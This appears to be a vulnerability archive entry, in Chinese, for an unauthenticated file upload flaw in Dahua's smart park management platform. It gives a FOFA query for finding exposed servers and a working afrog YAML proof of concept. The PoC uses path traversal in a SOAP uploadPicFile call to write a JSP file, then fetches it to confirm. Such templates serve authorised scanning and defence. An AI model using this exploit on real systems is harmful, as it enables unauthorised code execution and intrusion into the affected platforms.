---
title: 'dahua-zhyq-pio-fileupload: 大华智慧园区 前台 poi 文件上传'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-pio-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/yHsz9cKtiyhn5FnTiLE2KBGS2dHuanYacFcyyP1vg2tCuGCGXNhRV5Ky1o7Y5fLY_fobZO5ce48wIE_mO902ELF2o9tSP6qPkgRBYJsur_dSwQsmX9KLGcgmx5LmviuS
references:
- https://blog.csdn.net/2201_75756681/article/details/135364890
- https://developer.aliyun.com/article/1333161
- https://blog.csdn.net/2301_80127209/article/details/137539347
- https://cn-sec.com/archives/2014616.html
- https://www.lmboke.com/archives/da-hua-zhi-hui-yuan-qu-zong-he-guan-li-ping-tai-ren-yi-wen-jian-shang-chuan-lou-dong
- https://www.cnblogs.com/pursue-security/p/17663944.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0hasSubsystem%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/fliggyaa/fscanpoc
- https://www.ddpoc.com/poc/DVB-2023-4996.html
- https://zhuanlan.zhihu.com/p/644420854
---

# dahua-zhyq-pio-fileupload: 大华智慧园区 前台 poi 文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yHsz9cKtiyhn5FnTiLE2KBGS2dHuanYacFcyyP1vg2tCuGCGXNhRV5Ky1o7Y5fLY_fobZO5ce48wIE_mO902ELF2o9tSP6qPkgRBYJsur_dSwQsmX9KLGcgmx5LmviuS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="dahua-智慧园区综合管理平台"

## PoC

```yaml
id: dahua-zhyq-pio-fileupload

info:
  name: 大华智慧园区 前台 poi 文件上传
  author: 5ddddd
  severity: critical
  description: |-
    fofa: app="dahua-智慧园区综合管理平台"
  verified: true
  tags: dahua,fileupload
  created: 2023/08/22

set:
  randstr: randomLowercase(20)
  r2: randomLowercase(32)
  randbody: base64(r2)
rules:
  r0:
    request:
      method: POST
      path: /emap/webservice/gis/soap/poi
      headers:
        Content-Type: text/xml;charset=UTF-8
      body: "\
        <soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\" xmlns:res=\"http://response.webservice.poi.mapbiz.emap.dahuatech.com/\">\r\n\
        <soapenv:Header/>\r\n\
        <soapenv:Body>\r\n\
        <res:uploadPicFile>\r\n\
        <!--type: string-->\r\n\
        <arg0>/../../{{randstr}}.jsp</arg0>\r\n\
        <!--type: base64Binary-->\r\n\
        <arg1>{{randbody}}</arg1>\r\n\
        </res:uploadPicFile>\r\n\
        </soapenv:Body>\r\n\
        </soapenv:Envelope>\r\n\
        "
    expression: response.status == 200  && response.body.bcontains(b'xmlns:')
  r1:
    request:
      method: GET
      path: /upload/{{randstr}}.jsp
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(bytes(r2))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dahua-zhyq-pio-fileupload-大华智慧园区-前台-poi-文件上传.yaml`](../../pocs/2025/2025_dahua-zhyq-pio-fileupload-大华智慧园区-前台-poi-文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-pio-fileupload.yaml
- https://blog.csdn.net/2201_75756681/article/details/135364890
- https://developer.aliyun.com/article/1333161
- https://blog.csdn.net/2301_80127209/article/details/137539347
- https://cn-sec.com/archives/2014616.html
- https://www.lmboke.com/archives/da-hua-zhi-hui-yuan-qu-zong-he-guan-li-ping-tai-ren-yi-wen-jian-shang-chuan-lou-dong
- https://www.cnblogs.com/pursue-security/p/17663944.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0hasSubsystem%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/fliggyaa/fscanpoc
- https://www.ddpoc.com/poc/DVB-2023-4996.html
- https://zhuanlan.zhihu.com/p/644420854
